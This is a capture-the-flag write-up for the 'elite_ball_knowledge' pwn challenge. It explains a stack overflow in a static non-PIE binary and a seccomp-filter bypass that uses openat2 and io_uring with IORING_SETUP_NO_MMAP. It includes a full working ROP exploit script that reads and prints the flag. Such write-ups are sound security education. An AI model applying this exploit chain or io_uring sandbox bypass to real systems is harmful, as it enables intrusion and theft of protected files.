---
title: "elite_ball_knowledge — pwn"
date: "2026-05-30"
---

# elite_ball_knowledge · pwn · 551 pts

**Flag:** `grey{3l1t3_b4lL_kn0wLedge_is_just_more_syscalls}`

## Challenge
> Elite ball knowledge is knowing how to solve this challenge.

Connection: `nc elijah-balls.chal.zip 32267` (originally `challs.nusgreyhats.org 32267`; the
service was redeployed mid-competition onto a new host). Runs under `pwn.red/jail`
(Ubuntu 22.04 rootfs); the flag is at `flag.txt` in the process CWD (`/srv/app`).

## Recon
`handout/` had the binary, a `Dockerfile`, and a dummy `flag.txt`.

```
$ checksec elite_ball_knowledge
Arch:    amd64-64-little
RELRO:   Partial RELRO
Stack:   Canary found
NX:      NX enabled
PIE:     No PIE (0x400000)
... SHSTK, IBT (CET)
Statically linked, not stripped. main @ 0x40187d.
```

Static + No-PIE means every gadget and every `.bss` address is at a fixed location — ideal
for ROP. `main` reads input with `fgets` into a 16-byte stack buffer, then calls
`setup_sandbox()`. Two facts decided the whole challenge:

1. **The overflow is trivial and unguarded.** Despite "Canary found" in `checksec`, the
   vulnerable frame has no effective canary: `A*24` lands exactly on the saved return
   address (16-byte buffer + 8-byte saved `rbp`). The advertised CET shadow stack is **not
   enforced** by the jail's kernel/CPU, so a plain `ret`-based ROP chain runs unimpeded.
2. **A seccomp filter is installed *after* the overflow.** `setup_sandbox()` builds a
   libseccomp filter with default **ALLOW**, then `SCMP_ACT_ERRNO(1)` for every syscall
   number `0..335` **except** `60` (`exit`) and `231` (`exit_group`). Because the default is
   ALLOW, **everything `>= 336` is permitted**.

| syscall | status |
|---|---|
| `read(0)`, `write(1)`, `open(2)`, `openat(257)`, `mmap(9)`, `mprotect(10)`, `execve(59)` | **EPERM** |
| `exit(60)`, `exit_group(231)` | allowed |
| `io_uring_setup(425)`, `io_uring_enter(426)`, `close_range(436)`, `openat2(437)` | **allowed** (>= 336) |

So the classic open/read/write ORW is dead: `open`/`openat`, `read`, and `write` are all
blocked. The only file I/O left is **`openat2` (437)** to get a file descriptor, and
**io_uring (425/426)** to actually move bytes — io_uring performs the read/write
*in-kernel*, so it never issues the blocked `read`/`write` syscalls. That is the "more
syscalls" the title is hinting at.

## Vulnerability / key insight

**io_uring as a seccomp-ORW primitive.** io_uring lets you queue I/O operations
(`IORING_OP_READ`, `IORING_OP_WRITE`, …) into a submission queue (SQ) and have the kernel
execute them. Each operation is a *opcode*, not a syscall, so a filter that blocks
`read`/`write` by number does nothing to an io_uring `READ`/`WRITE`. You only need the two
ring-management syscalls (`io_uring_setup`, `io_uring_enter`), both of which are `>= 425`
and therefore allowed here.

The obstacle: io_uring normally hands you ring memory via `mmap` — and `mmap` is blocked. The
unlock is **`IORING_SETUP_NO_MMAP`** (Linux **≥ 6.5**): with this flag you supply your own
page-aligned memory for the rings and the SQE array, via
`params.sq_off.user_addr` (SQE memory) and `params.cq_off.user_addr` (ring memory). Since
the binary is No-PIE, I just point those at fixed, page-aligned `.bss` addresses that the ROP
chain pre-populates. No `mmap` needed.

**Deploy-specific catch.** The original host's kernel was **< 6.5** — `NO_MMAP` setups
fast-closed there, which made the challenge look unsolvable (see `solve/REMOTE-FINDINGS.md`).
The redeployed `elijah-balls.chal.zip` host runs a kernel **≥ 6.5**, so `NO_MMAP` works. I
proved this live with a one-shot oracle (`solve/diag.py elfwrite`) that used io_uring to
`WRITE` 16 bytes from `0x400000` to stdout and got the ELF header `\x7fELF` back — confirming
setup + enter + ring offsets all function.

Two more practical points:

- **Use the classic `sq_array`, not `NO_SQARRAY`.** `IORING_SETUP_NO_SQARRAY` needs kernel
  **≥ 6.6**; this host is 6.5.x, so a `NO_SQARRAY` chain returned 0 bytes. The portable path
  is the legacy SQ index array: write `sq_array[0]=0, sq_array[1]=1`, advance the SQ tail to
  2, and submit.
- **Don't clobber `sq_ring_mask`.** A naive "write the SQ tail" that stores a qword at
  `RINGS+0x04` also zeroes `sq_ring_mask` at `RINGS+0x08`. With `mask=0`, every `sq_array`
  index collapses to slot 0, so both submissions become the READ and the WRITE never runs.
  Fix: write the head/tail qword at `RINGS+0x00` (head=0, tail=2), leaving the kernel's
  `mask` at `+0x08` intact.

- **Short-read ordering.** Link the two SQEs with **`IOSQE_IO_HARDLINK`**, not
  `IOSQE_IO_LINK`. A flag read is short (the buffer is bigger than the file), and a *soft*
  link cancels the next SQE with `-ECANCELED` on a short result; a *hard* link runs the WRITE
  regardless.

## Exploitation

ROP plan (offset 24 to saved RIP, no canary):

1. `close_range(3, ~0, 0)` — close any stray fds so allocation is deterministic.
2. `openat2(AT_FDCWD, "flag.txt", &how, 24)` with a zeroed `open_how` (`O_RDONLY`) -> **fd 3**.
3. `io_uring_setup(4, &params)` with `params.flags = IORING_SETUP_NO_MMAP`,
   `sq_off.user_addr = SQES`, `cq_off.user_addr = RINGS` -> ring **fd 4**.
4. Hand-build two SQEs in `.bss`: SQE0 `READ(fd=3, BUF, 0x100)` with `IOSQE_IO_HARDLINK`,
   SQE1 `WRITE(fd=1, BUF, 0x100)`.
5. `sq_array[0]=0; sq_array[1]=1;` SQ `tail=2`.
6. `io_uring_enter(fd=4, to_submit=2, min_complete=2, IORING_ENTER_GETEVENTS)` — submits and
   blocks until both complete, so the flag is flushed before exit.
7. `exit_group(0)`.

All register loads use `0x0a`-free gadgets from the static binary (a stray newline would
truncate `fgets`). The memory-write primitive is `mov [rsi], rax` (`0x459545`); `r10` is set
with a `pop r10` gadget that first does `add al,[rax]`, so `rax` is pre-pointed at readable
memory `0x400100`.

**Delivery gotcha:** `pwn.red/jail` wires stdin through a **PTY**, so `shutdown(SHUT_WR)`
does *not* give `fgets` EOF — `fgets` only returns on a newline. The payload must end with
`\n`. (This single detail is why the earlier `exploit.py`, which relied on `shutdown`, never
fired even when its chain was correct.)

```python
#!/usr/bin/env python3
# elite_ball_knowledge — full ORW on the NO_MMAP io_uring primitive. solve/solve_v2.py
import os, sys, struct, socket, argparse
p64 = lambda x: struct.pack("<Q", x & 0xFFFFFFFFFFFFFFFF)

# gadgets (static, No-PIE; all 0x0a-free)
POP_RDI=0x403873; POP_RSI=0x4023e8; POP_RDX_RBX=0x48d1cb; POP_RAX=0x425d4c
POP_R10=0x42a995; ZERO_R8=0x480e34; SYSCALL=0x422726; WRITE_RSI_RAX=0x459545
READABLE=0x400100; JUNK=0x4e4000

# .bss layout (RINGS/SQES page-aligned: NO_MMAP requires user_addr & 0xfff == 0)
RINGS=0x4e4000; SQES=0x4e5000; PARAMS=0x4e6800
BUF=0x4e7000; HOW=0x4e7300; PATH=0x4e7400

NR_close_range=436; NR_openat2=437; NR_setup=425; NR_enter=426; NR_exit_group=231
AT_FDCWD=-100; NO_MMAP=0x4000; GETEVENTS=1; HARDLINK=1<<3; OP_READ=22; OP_WRITE=23

def w(addr,val):    return p64(POP_RSI)+p64(addr)+p64(POP_RAX)+p64(val)+p64(WRITE_RSI_RAX)
def set_r10(v):     return p64(POP_RAX)+p64(READABLE)+p64(POP_R10)+p64(v)   # pop r10 does add al,[rax]
def sc(nr,rdi=None,rsi=None,rdx=None,r10=None,zero_r8=False):
    c=b""
    if zero_r8:        c+=p64(ZERO_R8)
    if rdi is not None:c+=p64(POP_RDI)+p64(rdi)
    if rsi is not None:c+=p64(POP_RSI)+p64(rsi)
    if rdx is not None:c+=p64(POP_RDX_RBX)+p64(rdx)+p64(JUNK)
    if r10 is not None:c+=set_r10(r10)
    c+=p64(POP_RAX)+p64(nr)+p64(SYSCALL); return c
def sqe0(opcode,flags,fd): return (opcode&0xff)|((flags&0xff)<<8)|((fd&0xffffffff)<<32)

def build(path=b"flag.txt"):
    rop  = w(PATH, int.from_bytes(path,"little"))          # "flag.txt\0" (NUL from zero .bss)
    rop += w(PARAMS+0x08, NO_MMAP)                         # params.flags
    rop += w(PARAMS+0x48, SQES)                            # params.sq_off.user_addr
    rop += w(PARAMS+0x70, RINGS)                           # params.cq_off.user_addr
    rop += sc(NR_close_range, rdi=3, rsi=0xffffffff, rdx=0)
    rop += sc(NR_openat2, rdi=AT_FDCWD, rsi=PATH, rdx=HOW, r10=24)   # fd 3
    rop += sc(NR_setup, rdi=4, rsi=PARAMS)                           # fd 4
    rop += w(SQES+0x00, sqe0(OP_READ, HARDLINK, 3))                  # SQE0 READ(fd3,BUF,0x100)
    rop += w(SQES+0x10, BUF); rop += w(SQES+0x18, 0x100)
    rop += w(SQES+0x40, sqe0(OP_WRITE, 0, 1))                        # SQE1 WRITE(fd1,BUF,0x100)
    rop += w(SQES+0x50, BUF); rop += w(SQES+0x58, 0x100)
    rop += w(RINGS+0xc0, (1<<32)|0)                        # sq_array[0]=0, sq_array[1]=1
    rop += w(RINGS+0x00, (2<<32)|0)                        # head=0, tail=2 (mask at +8 preserved)
    rop += sc(NR_enter, rdi=4, rsi=2, rdx=2, r10=GETEVENTS, zero_r8=True)
    rop += sc(NR_exit_group, rdi=0)
    pl = b"A"*16 + p64(JUNK) + rop                         # offset 24 to saved RIP
    assert b"\n" not in pl
    return pl

def main():
    ap=argparse.ArgumentParser()
    ap.add_argument("--host", default=os.environ.get("EBK_HOST","elijah-balls.chal.zip"))
    ap.add_argument("--port", type=int, default=int(os.environ.get("EBK_PORT","32267")))
    ap.add_argument("--path", default="flag.txt"); ap.add_argument("--timeout", type=float, default=12.0)
    a=ap.parse_args(); pl=build(a.path.encode())
    s=socket.create_connection((a.host,a.port),timeout=a.timeout)
    s.sendall(pl+b"\n")                                    # PTY: fgets needs a newline
    s.settimeout(a.timeout); data=b""
    try:
        while True:
            c=s.recv(4096)
            if not c: break
            data+=c
    except socket.timeout: pass
    s.close(); sys.stdout.buffer.write(data)

if __name__=="__main__": main()
```

Running it returns 256 bytes (the fixed `0x100` WRITE), flag at the front:

```
$ python3 solve/solve_v2.py
grey{3l1t3_b4lL_kn0wLedge_is_just_more_syscalls}
```

## Flag & lesson
`grey{3l1t3_b4lL_kn0wLedge_is_just_more_syscalls}`

When a seccomp filter blocks I/O *by syscall number* (a low-range blocklist with an
implicit high-range ALLOW), **io_uring is a general ORW bypass**: queue `READ`/`WRITE`
opcodes and the kernel does the I/O without ever issuing the blocked syscalls. Two reusable
takeaways: (1) if `mmap` is also blocked, `IORING_SETUP_NO_MMAP` (kernel ≥6.5) lets you put
the rings in your own fixed `.bss`, turning io_uring into a pure-ROP primitive on a No-PIE
binary; and (2) always re-establish ground truth after a redeploy — the same exploit that
"can't work" on a <6.5 kernel works verbatim once the host moves to ≥6.5. Mind the small
sharp edges: classic `sq_array` (not `NO_SQARRAY`) below 6.6, don't zero `sq_ring_mask` when
setting the tail, hard-link the SQEs against short reads, and end the payload with `\n` for
the jail's PTY.
